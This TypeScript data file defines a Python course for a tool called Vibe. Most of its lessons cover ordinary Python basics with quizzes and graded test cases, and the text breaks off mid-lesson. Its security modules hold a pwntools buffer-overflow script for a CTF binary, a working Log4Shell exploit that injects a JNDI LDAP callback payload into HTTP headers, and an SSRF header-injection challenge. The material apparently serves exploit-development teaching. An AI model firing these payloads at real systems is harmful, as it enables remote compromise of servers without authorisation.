export interface QuizQuestion {
  question:    string;
  options:     string[];
  correct:     number;
  explanation: string;
}

export interface ChallengeTestCase {
  name:           string;
  input:          string;
  expectedOutput: string;
  regex?:         boolean;
}

export type ChallengeDifficulty = 'easy' | 'medium' | 'hard';

export interface LessonChallenge {
  description: string;
  starterCode:  string;
  language:     string;
  hints:        string[];
  xpReward:     number;
  testCases?:   ChallengeTestCase[];
  /** Difficulty rating — hard challenges award 2x XP */
  difficulty?:  ChallengeDifficulty;
}

/** Bonus challenge unlocked after completing the main challenge */
export interface BonusChallenge {
  description:  string;
  starterCode:  string;
  language:     string;
  hints:        string[];
  xpReward:     number;
  testCases?:   ChallengeTestCase[];
  difficulty:   ChallengeDifficulty;
}

export interface Lesson {
  id:          string;
  title:       string;
  theory:      string;
  codeExample: string;
  codeLanguage: string;
  quiz?:       QuizQuestion;
  challenge?:  LessonChallenge;
  xpReward:    number;
  /** Optional harder variant unlocked after completing the main challenge */
  bonusChallenge?: BonusChallenge;
}

export interface CourseModule {
  id:          string;
  title:       string;
  description: string;
  lessons:     Lesson[];
}

export interface Track {
  id:          string;
  language:    string;
  icon:        string;
  color:       string;
  description: string;
  vibeContext:  string;
  modules:     CourseModule[];
}

export const TRACKS: Track[] = [
{
  id: "python",
  language: "Python",
  icon: "\ud83d\udc0d",
  color: "#3776AB",
  description: "Python for exploit development, AI scripting, and security automation within Vibe.",
  vibeContext: "Python powers pwntools exploit scripts, Ollama API clients, and automation scripts that Vibe agents execute via the bash tool.",
  modules: [
  {
  id: "py-m0",
  title: "Python Fundamentals",
  description: "Core Python skills with automated test grading.",
  lessons: [
  {
    id: "py-m0-l1",
    title: "Input, Output & String Processing",
    theory: "Every script starts with reading input and writing output. Python's `input()` reads a line from stdin (stripping the trailing newline), and `print()` writes to stdout. For Vibe automation scripts, clean I/O is essential — agents parse your script's stdout to decide what to do next. Chaining `.strip()`, `.split()`, and `.join()` lets you reshape text data in a single expression.",
    codeExample: "# Read a name and greet\nname = input()\nprint(f'Hello, {name}!')\n\n# Read numbers, compute sum\nnums = input().split()\ntotal = sum(int(n) for n in nums)\nprint(total)",
    codeLanguage: "python",
    quiz: {
      question: "What does input().split() return when the user types '1 2 3'?",
      options: ["The integer 123", "The list ['1', '2', '3']", "The string '1 2 3'", "A tuple (1, 2, 3)"],
      correct: 1,
      explanation: "split() with no arguments splits on whitespace and returns a list of strings.",
    },
    challenge: {
      description: "Read a line of space-separated integers from stdin. Print their sum on one line, then their average (rounded to 2 decimal places) on the next line.",
      starterCode: "# Read integers and print sum + average\nnums = list(map(int, input().split()))\n# TODO: print sum\n# TODO: print average rounded to 2 decimal places",
      language: "python",
      hints: ["Use sum(nums) for the total", "Average is sum / len, use round(avg, 2)", "Print each value on its own line"],
      xpReward: 80,
      testCases: [
        { name: "Basic sum and average", input: "1 2 3 4 5", expectedOutput: "15\n3.0" },
        { name: "Single number", input: "42", expectedOutput: "42\n42.0" },
        { name: "Negative numbers", input: "-10 10 5", expectedOutput: "5\n1.67" },
      ],
    },
    xpReward: 40,
  },
  {
    id: "py-m0-l2",
    title: "Lists & Sorting",
    theory: "Lists are Python's workhorse data structure. Vibe agents frequently process lists of file paths, function names, or scan results. The `sorted()` function returns a new sorted list without mutating the original. For reverse order, pass `reverse=True`. Custom sorting uses the `key` parameter — e.g., `sorted(items, key=len)` sorts by length. List comprehensions like `[x for x in items if condition]` are the Pythonic way to filter.",
    codeExample: "# Sort strings by length\nwords = ['exploit', 'pwn', 'shellcode', 'nop']\nby_length = sorted(words, key=len)\nprint(by_length)  # ['pwn', 'nop', 'exploit', 'shellcode']\n\n# Filter and transform\nports = [22, 80, 443, 8080, 3306]\nhigh_ports = [p for p in ports if p > 1024]\nprint(high_ports)  # [8080, 3306]",
    codeLanguage: "python",
    quiz: {
      question: "What does sorted([3, 1, 2], reverse=True) return?",
      options: ["[1, 2, 3]", "[3, 2, 1]", "[2, 1, 3]", "None (sorts in place)"],
      correct: 1,
      explanation: "sorted() returns a new list in ascending order by default. reverse=True gives descending order: [3, 2, 1].",
    },
    challenge: {
      description: "Read N on the first line, then N lines each containing a word. Print the words sorted alphabetically (case-insensitive), one per line.",
      starterCode: "n = int(input())\nwords = []\nfor _ in range(n):\n    words.append(input())\n# TODO: sort case-insensitively and print each word",
      language: "python",
      hints: ["Use key=str.lower in sorted()", "Print each word on its own line with a for loop", "The original casing should be preserved in output"],
      xpReward: 80,
      testCases: [
        { name: "Basic alphabetical sort", input: "4\nbanana\napple\ncherry\nAvocado", expectedOutput: "apple\nAvocado\nbanana\ncherry" },
        { name: "Already sorted", input: "3\na\nb\nc", expectedOutput: "a\nb\nc" },
        { name: "Mixed case", input: "3\nZebra\nalpha\nBeta", expectedOutput: "alpha\nBeta\nZebra" },
      ],
    },
    xpReward: 40,
  },
  {
    id: "py-m0-l3",
    title: "Dictionaries & Counting",
    theory: "Dictionaries map keys to values in O(1) time — perfect for counting occurrences, caching results, and building lookup tables. The `collections.Counter` class automates frequency counting. For Vibe's agents, dictionaries model everything from tool registries to model configurations. The `.get(key, default)` method avoids KeyError exceptions, and dictionary comprehensions like `{k: v for k, v in items}` build dicts inline.",
    codeExample: "from collections import Counter\n\n# Count character frequencies\ntext = 'abracadabra'\nfreqs = Counter(text)\nprint(freqs.most_common(3))  # [('a', 5), ('b', 2), ('r', 2)]\n\n# Word frequency from input\nwords = 'the cat sat on the mat'.split()\nword_count = Counter(words)\nfor word, count in sorted(word_count.items()):\n    print(f'{word}: {count}')",
    codeLanguage: "python",
    quiz: {
      question: "What does Counter('hello') return?",
      options: ["{'h': 1, 'e': 1, 'l': 2, 'o': 1}", "5", "['h', 'e', 'l', 'l', 'o']", "{'hello': 1}"],
      correct: 0,
      explanation: "Counter iterates over the string character by character and counts each one: Counter({'l': 2, 'h': 1, 'e': 1, 'o': 1}).",
    },
    challenge: {
      description: "Read a line of space-separated words. Print each unique word and its count, sorted alphabetically, in the format 'word count' (one per line).",
      starterCode: "from collections import Counter\n\nwords = input().split()\n# TODO: count words\n# TODO: print sorted word counts",
      language: "python",
      hints: ["Use Counter(words) to get frequencies", "Sort the items with sorted(counter.items())", "Print with f'{word} {count}' format"],
      xpReward: 80,
      testCases: [
        { name: "Basic counting", input: "the cat sat on the mat", expectedOutput: "cat 1\nmat 1\non 1\nsat 1\nthe 2" },
        { name: "Single word repeated", input: "go go go", expectedOutput: "go 3" },
        { name: "All unique", input: "a b c", expectedOutput: "a 1\nb 1\nc 1" },
      ],
    },
    xpReward: 40,
  },
  ],
},
  {
  id: "py-m0b",
  title: "Control Flow & Functions",
  description: "Branching, loops, and reusable functions — the building blocks of every Python script.",
  lessons: [
  {
    id: "py-m0b-l1",
    title: "Conditional Logic: if/elif/else",
    theory: "Conditionals let your script make decisions. Python uses `if`, `elif`, and `else` with indentation-delimited blocks. You can combine conditions with `and`, `or`, and `not`, and chain comparisons like `1 < x < 10`. Short-circuit evaluation means Python stops as soon as the result is determined, which matters when later conditions have side effects or are expensive.",
    codeExample: "score = int(input())\n\nif score >= 90:\n    grade = 'A'\nelif score >= 80:\n    grade = 'B'\nelif score >= 70:\n    grade = 'C'\nelif score >= 60:\n    grade = 'D'\nelse:\n    grade = 'F'\n\nprint(grade)\n\n# Chained comparison\nage = 25\nif 18 <= age < 65:\n    print('working age')",
    codeLanguage: "python",
    quiz: {
      question: "What does `5 < x < 10` evaluate to when x = 7?",
      options: ["SyntaxError", "True", "False", "None"],
      correct: 1,
      explanation: "Python supports chained comparisons. `5 < 7 < 10` is equivalent to `5 < 7 and 7 < 10`, which is True.",
    },
    challenge: {
      description: "Read an integer from stdin. Print 'FizzBuzz' if divisible by both 3 and 5, 'Fizz' if only by 3, 'Buzz' if only by 5, or the number itself otherwise.",
      starterCode: "n = int(input())\n# TODO: print FizzBuzz, Fizz, Buzz, or the number",
      language: "python",
      hints: ["Check divisible-by-15 first (both 3 and 5)", "Use the modulo operator: n % 3 == 0", "The else case prints the number as-is"],
      xpReward: 25,
      testCases: [
        { name: "Divisible by both", input: "15", expectedOutput: "FizzBuzz" },
        { name: "Divisible by 3 only", input: "9", expectedOutput: "Fizz" },
        { name: "Divisible by 5 only", input: "10", expectedOutput: "Buzz" },
      ],
    },
    xpReward: 25,
  },
  {
    id: "py-m0b-l2",
    title: "Loops: for, while, range, enumerate",
    theory: "Loops repeat work. `for` iterates over any iterable (lists, strings, ranges); `while` runs until a condition is false. `range(start, stop, step)` generates integer sequences without allocating a list. `enumerate()` pairs each element with its index, saving you from manual counter variables. `break` exits a loop early; `continue` skips to the next iteration.",
    codeExample: "# range with step\nfor i in range(0, 10, 2):\n    print(i, end=' ')  # 0 2 4 6 8\nprint()\n\n# enumerate gives index + value\nfruits = ['apple', 'banana', 'cherry']\nfor idx, fruit in enumerate(fruits):\n    print(f'{idx}: {fruit}')\n\n# while with break\nn = 1\nwhile True:\n    if n * n > 50:\n        break\n    n += 1\nprint(n)  # 8 (first n where n^2 > 50)",
    codeLanguage: "python",
    quiz: {
      question: "What does list(range(1, 8, 2)) return?",
      options: ["[1, 2, 3, 4, 5, 6, 7]", "[1, 3, 5, 7]", "[2, 4, 6, 8]", "[1, 8, 2]"],
      correct: 1,
      explanation: "range(1, 8, 2) starts at 1, steps by 2, and stops before 8: [1, 3, 5, 7].",
    },
    challenge: {
      description: "Read an integer N from stdin. Print all integers from 1 to N that are NOT divisible by 3, one per line.",
      starterCode: "n = int(input())\n# TODO: loop from 1 to n, skip multiples of 3",
      language: "python",
      hints: ["Use range(1, n + 1) to include n", "Use `if i % 3 != 0` or `continue` for multiples of 3", "Print each qualifying number on its own line"],
      xpReward: 25,
      testCases: [
        { name: "Small range", input: "6", expectedOutput: "1\n2\n4\n5" },
        { name: "All pass", input: "2", expectedOutput: "1\n2" },
        { name: "Includes boundary", input: "9", expectedOutput: "1\n2\n4\n5\n7\n8" },
      ],
    },
    xpReward: 25,
  },
  {
    id: "py-m0b-l3",
    title: "Functions: def, Parameters & Return",
    theory: "Functions package reusable logic behind a name. `def` declares a function with positional and keyword parameters. Default arguments (`def greet(name='world')`) make parameters optional. Functions return values with `return`; without it they return `None`. Multiple return values are packed into a tuple. Type hints like `def add(a: int, b: int) -> int:` document intent without runtime enforcement.",
    codeExample: "def power(base, exp=2):\n    \"\"\"Raise base to exp (default: square).\"\"\"\n    return base ** exp\n\nprint(power(3))      # 9\nprint(power(2, 10))  # 1024\n\n# Multiple return values\ndef min_max(nums):\n    return min(nums), max(nums)\n\nlo, hi = min_max([4, 1, 7, 2])\nprint(lo, hi)  # 1 7",
    codeLanguage: "python",
    quiz: {
      question: "What does a Python function return if it has no `return` statement?",
      options: ["0", "An empty string", "None", "It raises an error"],
      correct: 2,
      explanation: "Functions without an explicit return statement implicitly return None.",
    },
    challenge: {
      description: "Read two integers A and B from a single line. Write a function `gcd(a, b)` that computes the greatest common divisor using the Euclidean algorithm. Print the result.",
      starterCode: "def gcd(a, b):\n    # TODO: Euclidean algorithm\n    pass\n\na, b = map(int, input().split())\nprint(gcd(a, b))",
      language: "python",
      hints: ["The Euclidean algorithm: while b != 0, set a, b = b, a % b", "Return a when b reaches 0", "Works for any positive integers"],
      xpReward: 30,
      testCases: [
        { name: "Common case", input: "12 8", expectedOutput: "4" },
        { name: "One divides the other", input: "7 21", expectedOutput: "7" },
        { name: "Coprime", input: "13 17", expectedOutput: "1" },
      ],
    },
    xpReward: 30,
  },
  {
    id: "py-m0b-l4",
    title: "List Comprehensions & Generators",
    theory: "List comprehensions are Python's concise syntax for building lists from iterables: `[expr for x in iterable if cond]`. They replace multi-line for-loop-with-append patterns and are faster because the loop runs in C inside the interpreter. Generator expressions use parentheses instead of brackets and produce values lazily — ideal when you only need to iterate once or the dataset is large. You can nest comprehensions for 2D operations.",
    codeExample: "# List comprehension: squares of evens\nsquares = [x * x for x in range(10) if x % 2 == 0]\nprint(squares)  # [0, 4, 16, 36, 64]\n\n# Generator expression: sum without building a list\ntotal = sum(x * x for x in range(1000000))\nprint(total)\n\n# Nested comprehension: flatten 2D list\nmatrix = [[1, 2], [3, 4], [5, 6]]\nflat = [val for row in matrix for val in row]\nprint(flat)  # [1, 2, 3, 4, 5, 6]",
    codeLanguage: "python",
    quiz: {
      question: "What is the difference between [x for x in range(5)] and (x for x in range(5))?",
      options: ["No difference", "Brackets create a list, parentheses create a generator", "Parentheses create a tuple", "Brackets are faster"],
      correct: 1,
      explanation: "Square brackets build a full list in memory. Parentheses create a generator that yields values one at a time, using minimal memory.",
    },
    challenge: {
      description: "Read a line of space-separated integers. Using a single list comprehension, print only the values that are both positive AND odd, each on its own line.",
      starterCode: "nums = list(map(int, input().split()))\n# TODO: list comprehension to filter positive odd numbers\n# TODO: print each on its own line",
      language: "python",
      hints: ["Positive means > 0, odd means % 2 != 0", "Combine conditions with `and` in the if clause", "Use a for loop or '\\n'.join() to print one per line"],
      xpReward: 25,
      testCases: [
        { name: "Mixed values", input: "3 -2 7 0 4 -5 1", expectedOutput: "3\n7\n1" },
        { name: "All negative", input: "-1 -3 -5", expectedOutput: "" },
        { name: "Single positive odd", input: "2 4 9 6", expectedOutput: "9" },
      ],
    },
    xpReward: 25,
  },
  ],
},
  {
  id: "py-m0c",
  title: "Data Structures & OOP",
  description: "Tuples, sets, classes, and file I/O — structuring data and code for larger programs.",
  lessons: [
  {
    id: "py-m0c-l1",
    title: "Tuples, Sets & When to Use Each",
    theory: "Tuples are immutable sequences — use them for fixed collections like coordinates or database rows. Because they are immutable, tuples are hashable and can be dictionary keys or set members. Sets are unordered collections of unique elements with O(1) membership testing. Set operations like union (`|`), intersection (`&`), and difference (`-`) solve overlap problems cleanly. Choose a list when order and mutation matter, a tuple when data is fixed, and a set when uniqueness and fast lookup matter.",
    codeExample: "# Tuples: immutable, hashable\npoint = (3, 4)\nx, y = point  # unpacking\nprint(x, y)\n\n# Sets: unique elements, fast membership\na = {1, 2, 3, 4}\nb = {3, 4, 5, 6}\nprint(a & b)  # {3, 4} — intersection\nprint(a | b)  # {1, 2, 3, 4, 5, 6} — union\nprint(a - b)  # {1, 2} — difference\n\n# Set for deduplication\nwords = ['go', 'stop', 'go', 'go', 'stop']\nunique = sorted(set(words))\nprint(unique)  # ['go', 'stop']",
    codeLanguage: "python",
    quiz: {
      question: "Why can tuples be used as dictionary keys but lists cannot?",
      options: ["Tuples are faster", "Tuples are immutable and therefore hashable", "Lists are too large", "It is a Python bug"],
      correct: 1,
      explanation: "Dictionary keys must be hashable. Tuples are immutable so their hash is stable. Lists are mutable, so Python disallows them as keys.",
    },
    challenge: {
      description: "Read two lines, each containing space-separated integers. Print the count of integers that appear in BOTH lines (set intersection size).",
      starterCode: "line1 = set(map(int, input().split()))\nline2 = set(map(int, input().split()))\n# TODO: print the number of common elements",
      language: "python",
      hints: ["Use the & operator or .intersection() method", "len() gives the count of elements in a set", "Convert each line to a set first for O(1) lookups"],
      xpReward: 25,
      testCases: [
        { name: "Some overlap", input: "1 2 3 4\n3 4 5 6", expectedOutput: "2" },
        { name: "No overlap", input: "1 2 3\n4 5 6", expectedOutput: "0" },
        { name: "Full overlap", input: "7 8 9\n9 8 7", expectedOutput: "3" },
      ],
    },
    xpReward: 25,
  },
  {
    id: "py-m0c-l2",
    title: "Classes: __init__, Methods & Properties",
    theory: "Classes bundle data and behavior into reusable objects. `__init__` initializes instance attributes when you call the class. Methods are functions defined inside the class that take `self` as their first parameter, giving them access to instance state. The `@property` decorator exposes a method as a read-only attribute, letting you add validation or computed values without changing the caller's syntax. The `__str__` method controls what `print()` outputs for your object.",
    codeExample: "class Rectangle:\n    def __init__(self, width, height):\n        self.width = width\n        self.height = height\n\n    @property\n    def area(self):\n        return self.width * self.height\n\n    def scale(self, factor):\n        self.width *= factor\n        self.height *= factor\n\n    def __str__(self):\n        return f'Rectangle({self.width}x{self.height})'\n\nr = Rectangle(5, 3)\nprint(r.area)   # 15\nr.scale(2)\nprint(r)        # Rectangle(10x6)",
    codeLanguage: "python",
    quiz: {
      question: "What is the purpose of `self` in Python methods?",
      options: ["It is a keyword that creates variables", "It refers to the current instance of the class", "It makes the method static", "It is optional and can be omitted"],
      correct: 1,
      explanation: "`self` is a reference to the current instance, giving the method access to instance attributes and other methods.",
    },
    challenge: {
      description: "Read a line with a name and an age (space-separated). Create a Person class with name and age attributes and a `greet()` method that returns 'Hello, I am <name> and I am <age> years old.' Print the greeting.",
      starterCode: "class Person:\n    # TODO: __init__ with name and age\n    # TODO: greet() method\n    pass\n\nparts = input().split()\nname = parts[0]\nage = int(parts[1])\np = Person(name, age)\nprint(p.greet())",
      language: "python",
      hints: ["__init__(self, name, age) stores them as self.name and self.age", "greet returns an f-string with self.name and self.age", "Make sure age prints as an integer, not a float"],
      xpReward: 30,
      testCases: [
        { name: "Basic greeting", input: "Alice 30", expectedOutput: "Hello, I am Alice and I am 30 years old." },
        { name: "Single char name", input: "X 1", expectedOutput: "Hello, I am X and I am 1 years old." },
        { name: "Large age", input: "Bob 99", expectedOutput: "Hello, I am Bob and I am 99 years old." },
      ],
    },
    xpReward: 30,
  },
  {
    id: "py-m0c-l3",
    title: "Inheritance & Polymorphism",
    theory: "Inheritance lets a child class reuse and extend a parent class. The child calls `super().__init__()` to initialize parent attributes, then adds its own. Method overriding replaces parent behavior, and polymorphism means the same method name can behave differently depending on the object's class. This is how frameworks like Vibe's tool registry work — each tool inherits a base interface and overrides the `execute` method with its own logic.",
    codeExample: "class Shape:\n    def __init__(self, name):\n        self.name = name\n\n    def area(self):\n        raise NotImplementedError\n\n    def describe(self):\n        return f'{self.name}: area={self.area()}'\n\nclass Circle(Shape):\n    def __init__(self, radius):\n        super().__init__('Circle')\n        self.radius = radius\n\n    def area(self):\n        return 3.14159 * self.radius ** 2\n\nclass Square(Shape):\n    def __init__(self, side):\n        super().__init__('Square')\n        self.side = side\n\n    def area(self):\n        return self.side ** 2\n\n# Polymorphism: same interface, different behavior\nshapes = [Circle(5), Square(4)]\nfor s in shapes:\n    print(s.describe())",
    codeLanguage: "python",
    quiz: {
      question: "What does `super().__init__()` do inside a child class?",
      options: ["Creates a new parent object", "Calls the parent class constructor to initialize inherited attributes", "Deletes the parent class", "It is syntactic sugar for self.__init__()"],
      correct: 1,
      explanation: "super().__init__() calls the parent class's __init__ method, ensuring inherited attributes are properly initialized before the child adds its own.",
    },
    challenge: {
      description: "Read a line containing a shape type and a number: 'circle <radius>' or 'square <side>'. Define a base Shape class and Circle/Square subclasses each with an area() method. Print the area rounded to 2 decimal places. Use 3.14159 for pi.",
      starterCode: "class Shape:\n    def area(self):\n        raise NotImplementedError\n\n# TODO: Circle(Shape) with radius\n# TODO: Square(Shape) with side\n\nparts = input().split()\nshape_type = parts[0]\nvalue = float(parts[1])\n# TODO: create the right shape, print area rounded to 2 decimals",
      language: "python",
      hints: ["Circle area: 3.14159 * radius ** 2", "Square area: side ** 2", "Use round(shape.area(), 2) for output"],
      xpReward: 30,
      testCases: [
        { name: "Circle", input: "circle 5", expectedOutput: "78.54" },
        { name: "Square", input: "square 4", expectedOutput: "16.0" },
        { name: "Small circle", input: "circle 1", expectedOutput: "3.14" },
      ],
    },
    xpReward: 30,
  },
  {
    id: "py-m0c-l4",
    title: "File I/O & Context Managers",
    theory: "Python reads and writes files with the built-in `open()` function. The `with` statement (context manager) guarantees the file is closed even if an error occurs — always prefer it over manual `open()`/`close()`. Reading modes: `'r'` for text, `'rb'` for binary. Writing modes: `'w'` truncates, `'a'` appends. `readlines()` returns a list of lines; iterating the file object yields lines one at a time for memory efficiency. For structured data, `json.load()` and `json.dump()` handle serialization.",
    codeExample: "import json\n\n# Writing text\nwith open('output.txt', 'w') as f:\n    f.write('line one\\n')\n    f.write('line two\\n')\n\n# Reading all lines\nwith open('output.txt', 'r') as f:\n    for line in f:\n        print(line.strip())\n\n# JSON round-trip\ndata = {'name': 'Vibe', 'version': 1, 'tools': ['bash', 'read', 'write']}\nwith open('config.json', 'w') as f:\n    json.dump(data, f, indent=2)\n\nwith open('config.json', 'r') as f:\n    loaded = json.load(f)\n    print(loaded['name'])  # Vibe",
    codeLanguage: "python",
    quiz: {
      question: "Why should you use `with open(...)` instead of calling `open()` and `close()` separately?",
      options: ["It is faster", "The with statement guarantees the file is closed even if an exception occurs", "open() without with does not work", "It uses less memory"],
      correct: 1,
      explanation: "The `with` statement invokes the file's context manager, which calls close() automatically in its __exit__ method — even if the block raises an exception.",
    },
    challenge: {
      description: "Read a filename on the first line and N lines of text after it. Write those N lines to the file, then read the file back and print the number of lines and total character count (excluding newlines) in the format 'lines:<N> chars:<C>'.",
      starterCode: "import sys\n\nfilename = input()\nlines = []\nfor line in sys.stdin:\n    lines.append(line.rstrip('\\n'))\n# TODO: write lines to filename\n# TODO: read back and count\n# TODO: print 'lines:<N> chars:<C>'",
      language: "python",
      hints: ["Use with open(filename, 'w') to write, joining lines with newlines", "Read back with open(filename, 'r') and use readlines()", "Character count: sum(len(line.strip()) for line in read_lines)"],
      xpReward: 35,
      testCases: [
        { name: "Three lines", input: "test.txt\nhello\nworld\nfoo", expectedOutput: "lines:3 chars:13" },
        { name: "Single line", input: "out.txt\nabcdef", expectedOutput: "lines:1 chars:6" },
        { name: "Empty strings", input: "e.txt\n\n\n", expectedOutput: "lines:2 chars:0" },
      ],
    },
    xpReward: 30,
  },
  ],
},
  {
  id: "py-m1",
  title: "Scripting for Vibe Agents",
  description: "Write Python scripts that Vibe's orchestrator runs via the bash tool.",
  lessons: [
  {
    id: "py-m1-l1",
    title: "Pwntools Exploit Scripts",
    theory: "Vibe's security agent can execute pwntools scripts via the bash tool. Pwntools is the standard Python library for CTF and exploit development. When you write a pwntools script, Vibe's `build` or `security` agent can run it with `python3 exploit.py` through the terminal. The script interacts with vulnerable binaries that Vibe's GDB Panel and Decompiler have already analyzed. The key pattern: use `process()` for local binaries and `remote()` for network targets. Vibe's ChallengeSystem provides binaries you can practice on.",
    codeExample: "from pwn import *\n\n# Connect to the vulnerable binary Vibe analyzed\np = process('./vulnerable_binary')\n\n# Read the leaked address from GDB Panel output\np.recvuntil(b'win() @ ')\nwin_addr = int(p.recvline().strip(), 16)\n\n# Build the payload: 72 bytes padding + return address\npayload = b'A' * 72 + p64(win_addr)\n\n# Send exploit\np.sendline(payload)\n\n# Get the flag\nprint(p.recvall().decode())",
    codeLanguage: "python",
    quiz: {
    question: "Which Vibe agent would you use to run a pwntools exploit script?",
    options: ["The Tutor agent", "The security or build agent via bash tool", "The explore agent", "The manus agent"],
    correct: 1,
    explanation: "Vibe's security and build agents can execute shell commands including Python scripts through the bash tool.",
  },
    challenge: {
    description: "Write a pwntools script that connects to a local binary, sends a 64-byte buffer overflow with a packed return address, and reads the output.",
    starterCode: "from pwn import *\n\np = process('./baby_pwn')\n# TODO: Read the leaked win() address\n# TODO: Build payload with correct offset\n# TODO: Send payload and read flag",
    language: "python",
    hints: ["The binary prints the win() address on startup - use recvuntil to capture it", "The buffer is 64 bytes, saved RBP is 8 bytes, saved RIP is 8 bytes above that = 72 byte offset", "Use p64() to pack the address in little-endian format"],
    xpReward: 100,
  },
    xpReward: 50,
  },
  {
    id: "py-m1-l2",
    title: "Ollama API Clients",
    theory: "Vibe connects to Ollama for local model inference. Understanding the Ollama HTTP API lets you write custom scripts that interact with the same models Vibe uses. The API runs at `http://localhost:11434`. The `/api/generate` endpoint handles completions, `/api/chat` handles conversations. Vibe's provider registry in `providers/ollama.ts` wraps these endpoints. Writing your own client helps you understand how Vibe streams responses and manages model context windows.",
    codeExample: "import requests\nimport json\n\nOLLAMA_URL = 'http://localhost:11434'\n\ndef chat_with_model(model: str, prompt: str) -> str:\n    response = requests.post(\n        f'{OLLAMA_URL}/api/generate',\n        json={'model': model, 'prompt': prompt, 'stream': False}\n    )\n    return response.json()['response']\n\ndef stream_response(model: str, prompt: str):\n    response = requests.post(\n        f'{OLLAMA_URL}/api/generate',\n        json={'model': model, 'prompt': prompt, 'stream': True},\n        stream=True\n    )\n    for line in response.iter_lines():\n        chunk = json.loads(line)\n        print(chunk.get('response', ''), end='', flush=True)\n\nresult = chat_with_model('qwen3-coder', 'Explain buffer overflows')\nprint(result)",
    codeLanguage: "python",
    quiz: {
    question: "What is the default Ollama API endpoint Vibe connects to?",
    options: ["http://localhost:8080", "http://localhost:11434", "http://localhost:3000", "http://localhost:5000"],
    correct: 1,
    explanation: "Ollama's default API runs on port 11434. Vibe auto-detects it at startup.",
  },
    challenge: {
    description: "Write a Python function that sends a streaming request to Ollama and prints each token as it arrives.",
    starterCode: "import requests\nimport json\n\ndef stream_ollama(model: str, prompt: str):\n    # TODO: POST to /api/generate with stream=True\n    # TODO: Iterate response lines\n    # TODO: Parse JSON and print each token\n    pass",
    language: "python",
    hints: ["Use requests.post with stream=True and json={'model': model, 'prompt': prompt, 'stream': True}", "Use response.iter_lines() to iterate over streaming chunks", "Each line is JSON - parse it and extract the 'response' field"],
    xpReward: 100,
  },
    xpReward: 50,
  },
  {
    id: "py-m1-l3",
    title: "Binary Analysis Automation",
    theory: "Vibe's GDB Panel and Decompiler analyze binaries interactively. Python scripts can automate this workflow by driving GDB via pwntools' `gdb` module or by parsing decompiler output. The pattern: use `subprocess` to invoke Vibe's analysis tools, parse the structured output, and feed results back into exploit development. Vibe's bash tool can run these automation scripts, letting agents chain binary analysis with exploit generation in a single workflow.",
    codeExample: "import subprocess\nimport re\n\ndef find_functions(binary_path: str) -> list[str]:\n    result = subprocess.run(\n        ['objdump', '-t', binary_path],\n        capture_output=True, text=True\n    )\n    functions = []\n    for line in result.stdout.splitlines():\n        match = re.search(r'\\bF\\b.*\\b(\\w+)$', line)\n        if match:\n            functions.append(match.group(1))\n    return functions\n\ndef check_protections(binary_path: str) -> dict:\n    result = subprocess.run(\n        ['checksec', '--file', binary_path, '--output', 'json'],\n        capture_output=True, text=True\n    )\n    import json\n    return json.loads(result.stdout)\n\nfuncs = find_functions('./target')\nprint(f'Found {len(funcs)} functions')",
    codeLanguage: "python",
    quiz: {
    question: "What Python module lets you run Vibe's binary analysis tools from a script?",
    options: ["pwntools.gdb", "subprocess", "os.system", "binary_tools"],
    correct: 1,
    explanation: "subprocess.run() is the standard way to invoke command-line tools like objdump, checksec, and GDB from Python scripts.",
  },
    challenge: {
    description: "Write a script that runs checksec on a binary and prints whether NX (no-execute) is enabled.",
    starterCode: "import subprocess\nimport json\n\ndef check_nx(binary_path: str) -> bool:\n    # TODO: Run checksec with JSON output\n    # TODO: Parse the JSON result\n    # TODO: Return True if NX is enabled\n    pass\n\nprint(check_nx('./baby_pwn'))",
    language: "python",
    hints: ["Use subprocess.run with ['checksec', '--file', binary_path, '--output', 'json']", "Parse stdout as JSON", "Look for the 'nx' key in the parsed output"],
    xpReward: 100,
  },
    xpReward: 50,
  },
  ],
},
  {
  id: "py-m2",
  title: "Security Automation",
  description: "Build security automation workflows that integrate with Vibe's tools.",
  lessons: [
  {
    id: "py-m2-l1",
    title: "CVE Exploit Scripts",
    theory: "Vibe's Exploit Guidance engine provides CVE-specific runbooks with reproduction steps and remediation. You can write Python scripts that automate these runbooks. The pattern: query Vibe's exploit guidance for a CVE, extract the reproduction steps, and build an automated exploit script. Vibe's security agent can then run this script against target systems. The key is structuring your exploit to output clean, parseable results that Vibe can display.",
    codeExample: "import requests\nimport sys\n\ndef exploit_cve_2021_44228(target_url: str, callback: str):\n    \"\"\"Log4Shell exploit - Vibe's Exploit Guidance provides this runbook.\"\"\"\n    payload = f'${{jndi:ldap://{callback}/exploit}}'\n    headers = {\n        'User-Agent': payload,\n        'X-Forwarded-For': payload,\n        'Referer': payload,\n    }\n    try:\n        response = requests.get(target_url, headers=headers, timeout=10)\n        print(f'[*] Sent payload to {target_url}')\n        print(f'[*] Response: {response.status_code}')\n        return response.status_code\n    except requests.exceptions.Timeout:\n        print('[!] Target timed out - may be processing payload')\n        return -1\n\nif __name__ == '__main__':\n    exploit_cve_2021_44228(sys.argv[1], sys.argv[2])",
    codeLanguage: "python",
    quiz: {
    question: "What Vibe engine provides CVE-specific reproduction steps?",
    options: ["ATLAS Matrix", "Exploit Guidance engine", "Red Team Probes", "Athena Ingestor"],
    correct: 1,
    explanation: "The Exploit Guidance engine provides precise CVE-specific runbooks with reproduction steps, exploit commands, and remediation guidance.",
  },
    challenge: {
    description: "Write a function that takes a URL and tests for Server-Side Request Forgery by injecting a callback URL into common headers.",
    starterCode: "import requests\n\ndef test_ssrf(target_url: str, callback_url: str) -> dict:\n    # TODO: Build headers with callback URL injection\n    # TODO: Send request with injected headers\n    # TODO: Return dict with status and headers tested\n    pass",
    language: "python",
    hints: ["Inject the callback URL into headers like X-Forwarded-For, Referer, and Origin", "Use requests.get with a timeout to avoid hanging", "Return a dict mapping each header name to the response status code"],
    xpReward: 120,
  },
    xpReward: 60,
  },
  {
    id: "py-m2-l2",
    title: "Subprocess Tool Chaining",
    theory: "Vibe agents chain tools together: scan with nmap, parse results, feed to exploit guidance, generate attack paths. Python's subprocess module is the glue. The pattern: run a Vibe tool, capture structured output (JSON or text), parse it, and feed it to the next tool. This is exactly how Vibe's agent loop works internally when the security agent runs multi-step workflows.",
